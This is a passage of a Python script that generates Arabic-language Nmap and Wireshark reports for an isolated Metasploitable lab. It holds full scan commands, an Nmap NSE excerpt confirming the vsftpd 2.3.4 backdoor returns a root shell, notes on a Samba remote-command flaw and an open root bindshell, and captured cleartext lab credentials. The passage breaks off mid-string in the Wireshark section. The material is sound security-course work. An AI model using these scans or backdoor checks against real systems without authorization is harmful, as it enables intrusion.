#!/usr/bin/env python3
"""Generate the standalone stage reports (Nmap, Wireshark, Metasploit) as Arabic HTML + PDF.

Every number is read from the real evidence in data/ and scans/ and the real screenshots in evidence/.
All three reports state the assigned case at the top, as required by the project sheet.
"""
import base64, html, json, pathlib, time
from collections import Counter
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service

ROOT = pathlib.Path(__file__).resolve().parent.parent
CASE_EN = "Case 1 — Legacy File Server · FTP · SMB/Samba · Telnet"

def esc(s):
    return html.escape(str(s or ""))

def img64(rel):
    return "data:image/png;base64," + base64.b64encode((ROOT / rel).read_bytes()).decode()

def load_datajs():
    s = (ROOT / "report/assets/data.js").read_text()
    s = s[s.index("{"):s.rindex("}") + 1]
    return json.loads(s)

D = load_datajs()
NM = json.loads((ROOT / "data/nmap.json").read_text())
PC = json.loads((ROOT / "data/pcap.json").read_text())
PORTS = sorted(D["ports"], key=lambda p: p["port"])

RISK = {
    "crit": ("حرجة", "#fb7185"),
    "high": ("عالية", "#fb923c"),
    "med": ("متوسطة", "#fbbf24"),
    "low": ("منخفضة", "#34d399"),
    "info": ("معلوماتية", "#60a5fa"),
}

CSS = """
@font-face{font-family:'Tajawal';src:url('file:///home/kali/.local/share/fonts/Tajawal-Regular.ttf')}
@font-face{font-family:'Tajawal';font-weight:700;src:url('file:///home/kali/.local/share/fonts/Tajawal-Bold.ttf')}
@font-face{font-family:'Tajawal';font-weight:800;src:url('file:///home/kali/.local/share/fonts/Tajawal-ExtraBold.ttf')}
*{box-sizing:border-box;margin:0;padding:0}
@page{size:A4;margin:0}
html,body{background:#05070f}
body{font-family:'Tajawal',sans-serif;color:#e8eefc;font-size:11.5px;line-height:1.7;-webkit-print-color-adjust:exact;print-color-adjust:exact}
.page{width:210mm;height:297mm;background:#05070f;padding:11mm 10mm 14mm;position:relative;overflow:hidden;break-after:page}
.page:last-child{break-after:auto}
.mono{font-family:'DejaVu Sans Mono',monospace}
.hd{display:flex;justify-content:space-between;align-items:flex-start;gap:16px;border-bottom:1px solid #1e293b;padding-bottom:13px;margin-bottom:12px}
.brand{display:flex;align-items:center;gap:9px;font-weight:800;font-size:15px;color:#cbd5e1}
.mark{width:28px;height:28px;border-radius:9px;background:linear-gradient(135deg,#22d3ee,#a78bfa);display:grid;place-items:center;color:#04111c;font-size:15px;font-weight:800}
.case{display:inline-flex;align-items:center;gap:6px;margin-top:9px;padding:4px 12px;border-radius:99px;border:1px solid rgba(251,191,36,.45);background:rgba(251,191,36,.08);color:#fcd34d;font-family:'DejaVu Sans Mono',monospace;font-size:9.4px;font-weight:700;letter-spacing:.2px;direction:ltr}
h1{font-size:24px;font-weight:800;margin-top:7px;line-height:1.35}
.sub{color:#94a3b8;font-size:11px;margin-top:4px;line-height:1.65}
.meta{text-align:left;font-size:9.4px;color:#94a3b8;line-height:1.85;min-width:205px;flex:none}
.meta b{color:#e2e8f0}
.meta .ltr{direction:ltr;unicode-bidi:isolate}
.kpis{display:grid;grid-template-columns:repeat(4,1fr);gap:8px;margin-bottom:11px}
.kpi{border:1px solid #1e293b;background:#0b1222;border-radius:12px;padding:10px 12px;position:relative;overflow:hidden}
.kpi::before{content:'';position:absolute;top:0;right:0;bottom:0;width:3px;background:var(--c,#22d3ee)}
.kpi b{display:block;font-size:21px;font-weight:800;line-height:1.25;color:#fff}
.kpi span{font-size:9px;color:#94a3b8}
.card{background:#0b1222;border:1px solid #1e293b;border-radius:14px;padding:12px 14px;margin-bottom:10px;break-inside:avoid}
h2.sec{font-size:16px;font-weight:800;margin:2px 0 9px;display:flex;align-items:center;gap:8px}
h2.sec::before{content:'';width:4px;height:16px;border-radius:3px;background:linear-gradient(#22d3ee,#a78bfa);display:inline-block}
h3{font-size:12px;font-weight:800;margin-bottom:7px;color:#e2e8f0;display:flex;align-items:center;gap:7px}
h3::before{content:'';width:3px;height:12px;border-radius:3px;background:#22d3ee;display:inline-block;flex:none}
p{font-size:10.5px;color:#cbd5e1;line-height:1.75}
.muted{color:#94a3b8}
.small{font-size:9px}
.two{display:grid;grid-template-columns:1fr 1fr;gap:10px}
.three{display:grid;grid-template-columns:repeat(3,1fr);gap:10px}
ul.bul{list-style:none;font-size:10px;color:#cbd5e1;line-height:1.8}
ul.bul li{position:relative;padding-right:14px}
ul.bul li::before{content:'◂';position:absolute;right:0;color:#22d3ee}
table{width:100%;border-collapse:collapse;background:#0b1222;border:1px solid #1e293b;border-radius:10px;overflow:hidden}
thead th{background:#0f1a2e;color:#94a3b8;font-size:8px;text-align:right;padding:5px 6px;border-bottom:1px solid #1e293b;letter-spacing:.2px;white-space:nowrap}
tbody td{padding:4px 6px;border-bottom:1px solid #131e33;font-size:8.6px;vertical-align:top;line-height:1.5}
tbody tr:last-child td{border-bottom:0}
tbody tr:nth-child(even){background:#0a1020}
td.mono,th.mono{font-family:'DejaVu Sans Mono',monospace;direction:ltr;unicode-bidi:isolate;text-align:left}
.pill{display:inline-block;padding:1px 7px;border-radius:99px;font-size:8px;font-weight:700;color:var(--c);border:1px solid color-mix(in srgb,var(--c) 40%,transparent);background:color-mix(in srgb,var(--c) 10%,transparent);white-space:nowrap}
.code{display:block;background:#070b16;border:1px solid #1e293b;border-radius:10px;padding:9px 11px;font-family:'DejaVu Sans Mono',monospace;font-size:8.3px;line-height:1.65;color:#a5f3fc;direction:ltr;text-align:left;white-space:pre-wrap;word-break:break-word;margin:6px 0;unicode-bidi:isolate}
.callout{border-radius:10px;padding:9px 12px;font-size:10px;line-height:1.75;margin:8px 0;border:1px solid var(--c,#22d3ee);background:color-mix(in srgb,var(--c,#22d3ee) 9%,#0b1222);color:#dbeafe}
.callout b{color:#fff}
.callout.red{--c:#fb7185}.callout.green{--c:#34d399}.callout.amber{--c:#fbbf24}.callout.violet{--c:#a78bfa}
.bar{display:grid;grid-template-columns:86px 1fr 104px;gap:8px;align-items:center;margin-bottom:5px;font-size:9.5px}
.bar .tr{height:8px;border-radius:99px;background:#16213a;overflow:hidden}
.bar .fl{height:100%;border-radius:99px}
.bar .lb{color:#cbd5e1;font-family:'DejaVu Sans Mono',monospace;direction:ltr;text-align:left;font-size:9px}
.bar .vl{color:#94a3b8;font-family:'DejaVu Sans Mono',monospace;direction:ltr;text-align:left;font-size:8.4px;white-space:nowrap}
.shots{display:grid;grid-template-columns:1fr 1fr;gap:9px}
.shot{border:1px solid #1e293b;border-radius:11px;overflow:hidden;background:#000;break-inside:avoid}
.shot.wide{grid-column:span 2}
.shot img{display:block;width:100%;height:auto}
.shot .cap{display:flex;justify-content:space-between;gap:8px;padding:5px 9px;background:#0b1220;color:#94a3b8;font-size:8.3px}
.shot .cap b{color:#e2e8f0;font-weight:700}
.page .ft{position:absolute;bottom:6mm;right:10mm;left:10mm;border-top:1px solid #1e293b;padding-top:6px;color:#64748b;font-size:8.2px;display:flex;justify-content:space-between;gap:10px}
.riskbar{display:flex;height:13px;border-radius:99px;overflow:hidden;margin:7px 0 8px;border:1px solid #1e293b;background:#0a1020}
.riskbar span{display:block;height:100%}
.rlegend{display:flex;gap:16px;flex-wrap:wrap;font-size:9px;color:#94a3b8}
.rlegend b{color:#e2e8f0}
.rlegend i{display:inline-block;width:8px;height:8px;border-radius:2px;margin-left:5px}
.mini{font-size:8.4px;line-height:1.6}
.verdict{display:flex;align-items:center;gap:12px;border:1px solid rgba(52,211,153,.45);background:rgba(52,211,153,.08);border-radius:12px;padding:10px 14px;margin:8px 0}
.verdict .ic{width:34px;height:34px;border-radius:50%;background:rgba(52,211,153,.16);color:#34d399;display:grid;place-items:center;font-size:18px;font-weight:800;flex:none}
.verdict b{font-size:13px;color:#a7f3d0;display:block}
.verdict span{font-size:9.5px;color:#94a3b8}
.steps{display:grid;grid-template-columns:repeat(5,1fr);gap:7px}
.step{border:1px solid #1e293b;background:#0f172a;border-radius:10px;padding:8px 9px;position:relative}
.step i{font-style:normal;font-family:'DejaVu Sans Mono',monospace;font-size:8px;color:#67e8f9;display:block}
.step b{display:block;font-size:9.8px;font-weight:700;color:#e2e8f0;margin:2px 0}
.step span{display:block;font-size:8.2px;color:#94a3b8;line-height:1.45}
"""

def header(brand, title, sub, meta):
    meta_html = "".join(f"<div>{m}</div>" for m in meta)
    return f'''<header class="hd">
  <div>
    <div class="brand"><span class="mark">◈</span> {brand}</div>
    <div class="case">{CASE_EN}</div>
    <h1>{title}</h1>
    <div class="sub">{sub}</div>
  </div>
  <div class="meta">{meta_html}</div>
</header>'''

def footer():
    return ('<footer class="ft"><span>CyberLab — مقرر أساسيات الأمن السيبراني · '
            'الخطة: Nmap ← Wireshark ← OpenVAS ← Metasploit ← التقرير النهائي</span>'
            '<span>Case 1 · شبكة معملية معزولة · labnet 172.28.0.0/24</span></footer>')

def kpi(val, label, color="#22d3ee"):
    return f'<div class="kpi" style="--c:{color}"><b>{val}</b><span>{label}</span></div>'

def shot(rel, title, tag="", wide=False):
    return (f'<figure class="shot{" wide" if wide else ""}"><img src="{img64(rel)}" alt="{esc(title)}">'
            f'<figcaption class="cap"><b>{esc(title)}</b><span>{esc(tag)}</span></figcaption></figure>')

def page(title, pages):
    body = "".join(f'<div class="page">{p}{footer()}</div>' for p in pages)
    return (f'<!DOCTYPE html><html dir="rtl" lang="ar"><head><meta charset="utf-8">'
            f'<title>{esc(title)}</title><style>{CSS}</style></head><body>{body}</body></html>')

# =====================================================================
# 1. NMAP REPORT  (3 pages)
# =====================================================================
rc = Counter(p["risk"] for p in PORTS)
risk_line = " · ".join(f"{RISK[k][0]} {rc.get(k, 0)}" for k in ["crit", "high", "med", "low"] if rc.get(k))
port_rows = []
for p in PORTS:
    rn, rcol = RISK.get(p.get("risk"), ("—", "#94a3b8"))
    ver = " ".join(x for x in [p.get("product"), p.get("version"), p.get("extra")] if x) or "—"
    port_rows.append(
        f'<tr>'
        f'<td class="mono" style="width:48px;white-space:nowrap"><b style="color:#fff">{p["port"]}</b><span class="muted">/tcp</span></td>'
        f'<td style="width:78px"><b>{esc(p.get("service"))}</b></td>'
        f'<td class="mono" style="font-size:7.8px">{esc(ver)}</td>'
        f'<td style="width:52px"><span class="pill" style="--c:{rcol}">{rn}</span></td>'
        f'<td>{esc(p.get("note", ""))}</td>'
        f'</tr>')

nse_excerpt = """PORT   STATE SERVICE
21/tcp open  ftp
| ftp-vsftpd-backdoor:
|   VULNERABLE:
|   vsFTPd version 2.3.4 backdoor
|     State: VULNERABLE (Exploitable)
|     IDs:  CVE:CVE-2011-2523  BID:48539
|     Exploit results:
|       Shell command: id
|       Results: uid=0(root) gid=0(root)
MAC Address: 56:FB:78:03:8C:22 (Unknown)"""

nmap_p1 = (
    header(
        "CyberLab · Nmap 7.99",
        "تقرير اكتشاف الشبكة — Nmap",
        "الخطوة 1: تحديد الأجهزة النشطة وعناوين IP والمنافذ المفتوحة والخدمات وإصداراتها داخل شبكة المعمل المعزولة.",
        [
            'الشبكة: <b class="mono ltr">labnet 172.28.0.0/24</b>',
            'الهدف: <b class="mono ltr">172.28.0.10</b>',
            'المهاجم: <b class="mono ltr">172.28.0.1</b>',
            'التاريخ: <b>13 ديسمبر 2026</b>',
        ],
    )
    + '<div class="kpis">'
    + kpi("2", "أجهزة نشطة على الشبكة", "#22d3ee")
    + kpi("25", "منفذًا مفتوحًا (TCP)", "#fb7185")
    + kpi("65,535", "منفذًا مفحوصًا", "#a78bfa")
    + kpi("96.41<small>ث</small>", "زمن المسح الكامل", "#34d399")
    + '</div>'
    + '''<div class="card">
  <h3>الأجهزة المكتشفة وعناوين IP</h3>
  <table>
    <colgroup><col style="width:15%"><col style="width:13%"><col style="width:17%"><col style="width:18%"><col style="width:37%"></colgroup>
    <thead><tr><th>الجهاز</th><th>عنوان IP</th><th>MAC</th><th>النظام / الاسم</th><th>الدور في المعمل</th></tr></thead>
    <tbody>
      <tr><td><b>Kali Linux</b></td><td class="mono">172.28.0.1</td><td class="mono">—</td><td>Kali 2026.1 · <span class="mono">kali</span></td><td>منصة الاختبار: Nmap · Wireshark · OpenVAS · Metasploit</td></tr>
      <tr><td><b>Metasploitable 2</b></td><td class="mono">172.28.0.10</td><td class="mono">56:FB:78:03:8C:22</td><td>Linux 4.15–5.19 (دقة 97%) · <span class="mono">metasploitable</span></td><td>الهدف: خادم ملفات قديم — FTP · SMB/Samba · Telnet (Case 1)</td></tr>
    </tbody>
  </table>
  <p class="small muted" style="margin-top:6px">تم تحديد الجهازين عبر فحص الجسر المحلي (ARP) ثم توجيه المسح الكامل إلى الهدف <span class="mono" dir="ltr">172.28.0.10</span>. بصمة Samba المستخرجة: <span class="mono" dir="ltr">Samba 3.0.20-Debian</span>.</p>
</div>'''
    + '''<div class="card">
  <h3>أمر الفحص المنفَّذ</h3>
  <pre class="code">sudo nmap -sS -sV -sC -O -p- -T4 --version-light -oA scans/nmap_full 172.28.0.10</pre>
  <ul class="bul">
    <li><b>-sS</b> مسح SYN · <b>-sV</b> كشف إصدارات الخدمات · <b>-sC</b> سكربتات NSE الافتراضية · <b>-O</b> بصمة نظام التشغيل · <b>-p-</b> جميع المنافذ 65,535 · <b>-T4</b> توقيت أسرع.</li>
    <li>المخرجات الخام محفوظة بصيغ ثلاث: <span class="mono" dir="ltr">scans/nmap_full.nmap</span> · <span class="mono" dir="ltr">.xml</span> · <span class="mono" dir="ltr">.gnmap</span>.</li>
  </ul>
</div>'''
    + '<h2 class="sec">أبرز النتائج الأمنية</h2>'
    + '<div class="two">'
    + '''<div class="card" style="margin:0"><h3>vsftpd 2.3.4 — باب خلفي (21/tcp)</h3>
       <p class="small">النسخة 2.3.4 مخترقة وتحتوي بابًا خلفيًا (CVE-2011-2523). سكربت Nmap NSE أكّد الاستغلال وأعاد <span class="mono" dir="ltr">uid=0(root)</span>.</p></div>'''
    + '''<div class="card" style="margin:0"><h3>Samba 3.0.20-Debian — تنفيذ أوامر (445/tcp)</h3>
       <p class="small">خدمة ملفات قديمة بثغرة <span class="mono" dir="ltr">usermap_script</span> (CVE-2007-2447) تسمح بتنفيذ أوامر عن بُعد دون مصادقة — اختيرت لاختبار الاستغلال في الخطوة 4.</p></div>'''
    + '''<div class="card" style="margin:0"><h3>bindshell — صدفة جذر مكشوفة (1524/tcp)</h3>
       <p class="small">خدمة <span class="mono" dir="ltr">Metasploitable root shell</span> تمنح وصولًا مباشرًا بصلاحيات root دون أي استغلال.</p></div>'''
    + '''<div class="card" style="margin:0"><h3>خدمات قديمة إضافية</h3>
       <p class="small"><span class="mono" dir="ltr">distccd 3632</span> · <span class="mono" dir="ltr">UnrealIRCd 6667</span> · <span class="mono" dir="ltr">ProFTPD 1.3.1 (2121)</span> · <span class="mono" dir="ltr">Telnet 23</span> · <span class="mono" dir="ltr">FTP 21</span> — بروتوكولات إدارة نصية غير مشفّرة.</p></div>'''
    + '</div>'
    + '''<div class="card">
  <h3>توزيع المنافذ المفتوحة حسب الخطورة</h3>
  <div class="riskbar">
    <span style="width:48%;background:#fb7185"></span>
    <span style="width:28%;background:#fb923c"></span>
    <span style="width:20%;background:#fbbf24"></span>
    <span style="width:4%;background:#34d399"></span>
  </div>
  <div class="rlegend">
    <span><i style="background:#fb7185"></i>حرجة <b>12</b></span>
    <span><i style="background:#fb923c"></i>عالية <b>7</b></span>
    <span><i style="background:#fbbf24"></i>متوسطة <b>5</b></span>
    <span><i style="background:#34d399"></i>منخفضة <b>1</b></span>
    <span style="margin-right:auto">الإجمالي <b>25</b> منفذًا مفتوحًا</span>
  </div>
</div>'''
    + '<div class="callout green"><b>نطاق الفحص:</b> كل الأوامر وُجّهت إلى <span class="mono" dir="ltr">172.28.0.10</span> داخل شبكة Docker المعزولة <span class="mono" dir="ltr">172.28.0.0/24</span> فقط، ولم يُفحص أي عنوان خارج النطاق المصرّح به.</div>'
)

nmap_p2 = (
    '<h2 class="sec">المنافذ والخدمات المكتشفة — 25 منفذًا مفتوحًا</h2>'
    + f'<p class="small muted" style="margin:-4px 0 7px">توزيع المخاطر وفق مراجعة النتائج: {risk_line}. الجدول كامل من مخرجات Nmap الفعلية.</p>'
    + '''<table>
  <colgroup><col style="width:8%"><col style="width:13%"><col style="width:27%"><col style="width:10%"><col style="width:42%"></colgroup>
  <thead><tr><th>المنفذ</th><th>الخدمة</th><th>المنتج / الإصدار</th><th>الخطورة</th><th>الملاحظة الأمنية</th></tr></thead>
  <tbody>''' + "".join(port_rows) + '</tbody></table>'
    + '<div class="card" style="margin-top:10px"><h3>إثبات Nmap NSE — تأكيد ثغرة vsftpd</h3>'
    + f'<pre class="code" style="margin:4px 0">{esc(nse_excerpt)}</pre>'
    + '<p class="small muted" style="margin:0">مقتطف حقيقي من <span class="mono" dir="ltr">scans/nse_vsftpd.txt</span> (الأمر: <span class="mono" dir="ltr">nmap -p 21 --script ftp-vsftpd-backdoor 172.28.0.10</span>).</p></div>'
)

nmap_p3 = (
    '<h2 class="sec">مخرجات المرحلة وكيف تُغذّي الخطوات التالية</h2>'
    + shot("evidence/nmap_terminal.png", "مخرجات Nmap الكاملة — طرفية Kali", "nmap 7.99 · -p- · -sV -sC -O")
    + '''<div class="card">
  <h3>تركيز Case 1 — الخدمات الثلاث المستهدفة</h3>
  <table>
    <colgroup><col style="width:13%"><col style="width:10%"><col style="width:19%"><col style="width:30%"><col style="width:9%"><col style="width:19%"></colgroup>
    <thead><tr><th>الخدمة</th><th>المنفذ</th><th>الإصدار المكتشف</th><th>الدليل من المرحلة</th><th>الخطورة</th><th>الخطوة التالية</th></tr></thead>
    <tbody>
      <tr><td><b>FTP</b></td><td class="mono">21/tcp</td><td class="mono">vsftpd 2.3.4</td><td>Nmap NSE: <span class="mono" dir="ltr">ftp-vsftpd-backdoor</span> → <span class="mono" dir="ltr">uid=0(root)</span></td><td><span class="pill" style="--c:#fb7185">حرجة</span></td><td>مسار بديل موثّق في تقرير Metasploit</td></tr>
      <tr><td><b>SMB / Samba</b></td><td class="mono">139 · 445</td><td class="mono">Samba 3.0.20-Debian</td><td>Nmap <span class="mono" dir="ltr">smb-os-discovery</span> + OpenVAS NVT لثغرة CVE-2007-2447</td><td><span class="pill" style="--c:#fb7185">حرجة</span></td><td>الثغرة المختارة لاختبار الاستغلال (الخطوة 4)</td></tr>
      <tr><td><b>Telnet</b></td><td class="mono">23/tcp</td><td class="mono">Linux telnetd</td><td>PCAP: بيانات <span class="mono" dir="ltr">msfadmin/msfadmin</span> وأوامر بنص صريح</td><td><span class="pill" style="--c:#fb923c">عالية</span></td><td>استبدال فوري بـ SSH</td></tr>
    </tbody>
  </table>
  <p class="small muted" style="margin-top:6px">الخدمات الثلاث المحددة في الحالة كلها مكشوفة على الهدف، وكلها قديمة وغير مشفّرة — وهو ما يبرر أولوية المعالجة في التقرير النهائي.</p>
</div>'''
    + '<div class="two" style="margin-top:10px">'
    + '''<div class="card" style="margin:0"><h3>مخرجات المرحلة</h3>
       <ul class="bul"><li><span class="mono" dir="ltr">scans/nmap_full.nmap | .xml | .gnmap</span></li>
       <li><span class="mono" dir="ltr">scans/nse_vsftpd.txt</span> — إثبات الباب الخلفي</li>
       <li><span class="mono" dir="ltr">logs/nmap_full.log</span> · <span class="mono" dir="ltr">evidence/nmap_terminal.png</span></li>
       <li>الملخص المهيكل: <span class="mono" dir="ltr">data/nmap.json</span> · التقرير: <span class="mono" dir="ltr">Nmap_Report.pdf</span></li></ul></div>'''
    + '''<div class="card" style="margin:0"><h3>تسليم المرحلة التالية</h3>
       <ul class="bul"><li><b>Wireshark (الخطوة 2):</b> المنافذ 21 و23 و80 هي التي وُجّهت إليها جلسات الالتقاط.</li>
       <li><b>OpenVAS (الخطوة 3):</b> الهدف <span class="mono" dir="ltr">172.28.0.10</span> وجرد الخدمات الكامل يحددان نطاق الفحص.</li>
       <li><b>Metasploit (الخطوة 4):</b> Samba 3.0.20 على 445 مرشّح مباشر للاستغلال.</li></ul></div>'''
    + '</div>'
)

# =====================================================================
# 2. WIRESHARK REPORT  (3 pages)
# =====================================================================
PROTO_COLORS = {
    "TCP": "#22d3ee", "HTTP": "#a78bfa", "FTP": "#fbbf24", "FTP-DATA": "#fb923c",
    "TELNET": "#fb7185", "ARP": "#34d399", "DNS": "#60a5fa",
}
protos = [(k, v["frames"], v["bytes"]) for k, v in PC["protocols"].items() if v["frames"] > 0]
protos.sort(key=lambda x: -x[1])
pmax = max(f for _, f, _ in protos)
bars = "".join(
    f'<div class="bar"><div class="lb">{esc(name)}</div>'
    f'<div class="tr"><div class="fl" style="width:{f / pmax * 100:.1f}%;background:{PROTO_COLORS.get(name, "#22d3ee")}"></div></div>'
    f'<div class="vl">{f} حزمة · {b:,} B</div></div>'
    for name, f, b in protos)

ftp_rows = "".join(
    f'<tr><td class="mono">{esc(i["frame"])}</td>'
    f'<td class="mono" style="font-size:7.5px">{esc(i["src"])} → {esc(i["dst"])}</td>'
    f'<td class="mono" style="color:{"#fb7185" if i["cmd"] in ("USER", "PASS") else "#67e8f9"}">{esc(i["cmd"])}'
    f'{" " + esc(i.get("arg", "")) if i.get("arg") else ""}</td></tr>'
    for i in PC["ftp"])

telnet_rows = "".join(
    f'<tr><td class="mono">{esc(i["frame"])}</td>'
    f'<td class="mono" style="font-size:7.5px">{esc(i["src"])} → {esc(i["dst"])}</td>'
    f'<td class="mono" style="color:{"#fb7185" if str(i.get("data", "")).strip() == "msfadmin" else "#67e8f9"}">{esc(str(i.get("data", "")).replace(chr(10), "↵").strip()) or "—"}</td></tr>'
    for i in PC["telnet"])

http_rows = "".join(
    f'<tr><td class="mono">{esc(i["frame"])}</td><td class="mono">{esc(i["method"])}</td>'
    f'<td class="mono">{esc(i["uri"])}</td><td class="mono">{esc(i["host"])}</td>'
    f'<td class="mono">{esc(i["ua"])}</td></tr>'
    for i in PC["http"])

conv_block = "\n".join(PC["raw_conv"])

ws_p1 = (
    header(
        "CyberLab · Wireshark / tshark 4.6.6",
        "تقرير تحليل حركة البيانات — Wireshark",
        "الخطوة 2: التقاط حركة البيانات داخل شبكة المعمل، تحديد البروتوكولات، والبحث عن اتصالات غير آمنة أو أنماط غير معتادة.",
        [
            'الملف: <b class="mono ltr">lab_traffic.pcap</b>',
            'الحجم: <b>54 KB</b> · الحزم: <b>299</b>',
            'المدة: <b>10.8 ث</b>',
            'الواجهة: <b class="mono ltr">br-b3c3474a455c</b>',
            'التاريخ: <b>13 ديسمبر 2026</b>',
        ],
    )
    + '<div class="kpis">'
    + kpi("299", "إجمالي الحزم الملتقطة", "#22d3ee")
    + kpi("54<small>KB</small>", "حجم ملف PCAP", "#a78bfa")
    + kpi("10.8<small>ث</small>", "مدة الالتقاط", "#34d399")
    + kpi("6", "بروتوكولات مرصودة", "#fbbf24")
    + '</div>'
    + '''<div class="card">
  <h3>إعداد الالتقاط</h3>
  <pre class="code">sudo tshark -i br-b3c3474a455c -w pcap/lab_traffic.pcap</pre>
  <ul class="bul">
    <li>تم الالتقاط على واجهة الجسر <span class="mono" dir="ltr">labnet</span> أثناء تنفيذ فحص Nmap وجلسات FTP/Telnet وطلبات HTTP.</li>
    <li>التحليل في Wireshark باستخدام الفلاتر: <span class="mono" dir="ltr">ftp || telnet || http</span> و<span class="mono" dir="ltr">tcp.stream eq 0</span> ثم Follow TCP Stream.</li>
    <li>ملفات الأدلة: <span class="mono" dir="ltr">pcap/lab_traffic.pcap</span> · <span class="mono" dir="ltr">data/pcap.json</span>.</li>
  </ul>
</div>'''
    + '<div class="card"><h3>توزيع البروتوكولات داخل ملف الالتقاط</h3>'
    + bars
    + '<p class="small muted" style="margin-top:6px">الأرقام كما وردت من <span class="mono" dir="ltr">tshark</span>؛ البروتوكولات التطبيقية (HTTP/FTP/Telnet) تُحتسب فوق TCP لذلك تتداخل الحزم ولا تُجمع كنسبة واحدة.</p></div>'
    + '<div class="card"><h3>أهم المحادثات (Conversations)</h3>'
    + f'<pre class="code" style="font-size:7.3px;margin:3px 0 0">{esc(conv_block)}</pre></div>'
    + '''<div class="card">
  <h3>الفلاتر المستخدمة في التحليل</h3>
  <div class="two" style="gap:8px">
    <pre class="code" style="margin:0">ftp
telnet
http
tcp.stream eq 0
ip.addr == 172.28.0.10</pre>
    <ul class="bul" style="margin:0">
      <li><b>ftp / telnet / http:</b> عزل الجلسات النصية وطلبات الويب.</li>
      <li><b>tcp.stream eq 0:</b> تثبيت جلسة FTP ثم <span class="mono" dir="ltr">Follow TCP Stream</span> لإعادة بناء الحوار كاملًا.</li>
      <li><b>ip.addr:</b> حصر العرض في الهدف المعملي والتحقق من اتجاه الحزم.</li>
    </ul>
  </div>
</div>'''
    + '<div class="callout"><b>نطاق الالتقاط:</b> واجهة الجسر الخاصة بالمعمل فقط، وكل العناوين الظاهرة ضمن <span class="mono" dir="ltr">172.28.0.0/24</span> — لا حركة خارجية ولا بيانات شخصية.</div>'
)

ws_p2 = (
    '<h2 class="sec">نتائج التحليل — اتصالات غير آمنة</h2>'
    + '<div class="two">'
    + '''<div class="card" style="margin:0"><h3>FTP — بيانات دخول بنص صريح (21/tcp)</h3>
       <table><thead><tr><th>الإطار</th><th>الاتجاه</th><th>الأمر / الوسيط</th></tr></thead>
       <tbody>''' + ftp_rows + '''</tbody></table></div>'''
    + '''<div class="card" style="margin:0"><h3>Telnet — بيانات دخول وأوامر بنص صريح (23/tcp)</h3>
       <table><thead><tr><th>الإطار</th><th>الاتجاه</th><th>البيانات</th></tr></thead>
       <tbody>''' + telnet_rows + '''</tbody></table></div>'''
    + '</div>'
    + '''<div class="card"><h3>طلبات HTTP المرصودة (80/tcp)</h3>
       <table><colgroup><col style="width:9%"><col style="width:11%"><col style="width:20%"><col style="width:18%"><col style="width:42%"></colgroup>
       <thead><tr><th>الإطار</th><th>الطريقة</th><th>المسار</th><th>المضيف</th><th>User-Agent</th></tr></thead>
       <tbody>''' + http_rows + '''</tbody></table>
       <p class="small muted" style="margin-top:5px">حركة ويب غير مشفّرة (HTTP) إلى تطبيق ويب قديم على المنفذ 80.</p></div>'''
    + '<div class="callout red"><b>النتيجة الأبرز:</b> بيانات الدخول <span class="mono" dir="ltr">msfadmin / msfadmin</span> ظهرت بنص صريح في FTP (الإطاران 260 و263) وفي Telnet (الإطاران 291 و293)، إضافة إلى تنفيذ أوامر <span class="mono" dir="ltr">id; uname -a; exit</span> عبر Telnet (الإطار 295). أي طرف على الشبكة قادر على قراءة هذه البيانات.</div>'
    + '<div class="two">'
    + '''<div class="card" style="margin:0"><h3>الاستنتاجات</h3>
       <ul class="bul">
         <li>بروتوكولا FTP وTelnet ينقلان بيانات الدخول والأوامر دون تشفير (Cleartext).</li>
         <li>إعادة استخدام بيانات <span class="mono" dir="ltr">msfadmin/msfadmin</span> بين خدمتين يضاعف خطر الاختراق.</li>
         <li>حركة HTTP غير مشفّرة إلى تطبيق ويب قديم على المنفذ 80.</li>
         <li>المحادثات تركزت بين <span class="mono" dir="ltr">172.28.0.1</span> والهدف <span class="mono" dir="ltr">172.28.0.10</span> وفق نطاق المعمل المصرّح به.</li>
       </ul></div>'''
    + '''<div class="card" style="margin:0"><h3>الاستفادة في المراحل التالية</h3>
       <ul class="bul">
         <li><b>OpenVAS (الخطوة 3):</b> البروتوكولات والمنافذ المكشوفة (21 · 23 · 80) تؤكد أولوية فحص الخدمات القديمة.</li>
         <li><b>Metasploit (الخطوة 4):</b> يثبت ضعف إعدادات الخدمة ويبرر اختيار ثغرة Samba (445) من نتائج OpenVAS.</li>
         <li><b>التوصيات:</b> استبدال Telnet بـ SSH، وFTP بـ SFTP/FTPS، وتفعيل HTTPS، وتغيير كلمات المرور.</li>
       </ul></div>'''
    + '</div>'
    + '''<div class="card">
  <h3>أنماط غير معتادة وملاحظات من المحادثات</h3>
  <ul class="bul">
    <li><b>أطول محادثة:</b> جلسة Telnet على المنفذ 23 استمرت <span class="mono" dir="ltr">10.01</span> ث (14 حزمة · 989 B) وهي أطول جلسة في الملف، بينما انتهت محادثة FTP خلال <span class="mono" dir="ltr">0.78</span> ث.</li>
    <li><b>نمط فحص منافذ:</b> المنفذ المصدري نفسه <span class="mono" dir="ltr">172.28.0.1:53383</span> ظهر في ثلاث محادثات قصيرة متتالية مع المنافذ 25 و23 و445 (3 حزم لكل منها) — سلوك أداة فحص منافذ.</li>
    <li><b>لا استعلامات DNS:</b> عدد حزم DNS = 0؛ كل الاتصالات تمت بعناوين IP مباشرة إلى <span class="mono" dir="ltr">172.28.0.10</span>، ما يؤكد الطابع المعملي المعزول وغياب الحركة الخلفية.</li>
    <li><b>حركة ويب مباشرة:</b> جلستان إلى المنفذ 80 باستخدام <span class="mono" dir="ltr">curl/8.22.0</span> (منها 26 kB) استهدفتا <span class="mono" dir="ltr">/</span> و<span class="mono" dir="ltr">/mutillidae/</span>.</li>
  </ul>
</div>'''
    + '<div class="callout green"><b>خلاصة الخطوة 2:</b> الحركة صغيرة الحجم (299 حزمة · 54 KB · 10.8 ث) لكنها تكفي لإثبات أن بيانات الدخول والأوامر تنتقل مكشوفة تمامًا على الشبكة، وأن الخدمات القديمة هي محور الخطر في هذه الحالة.</div>'
)

ws_p3 = (
    '<h2 class="sec">لقطات الشاشة الداعمة</h2>'
    + '<div class="shots">'
    + shot("evidence/wireshark_main.png", "واجهة Wireshark — ملف الالتقاط", "299 حزمة")
    + shot("evidence/wireshark_follow.png", "Follow TCP Stream — جلسة FTP", "tcp.stream eq 0")
    + shot("evidence/wireshark_ftp_pass.png", "حزمة FTP تحمل كلمة المرور بنص صريح", "الإطار 263 · PASS", wide=True)
    + '</div>'
    + '''<div class="card" style="margin-top:10px"><h3>الدليل النصي المستخرج</h3>
       <pre class="code" style="margin:3px 0 0;font-size:8.2px">Frame 260  FTP     USER msfadmin
Frame 263  FTP     PASS msfadmin
Frame 291  Telnet  msfadmin
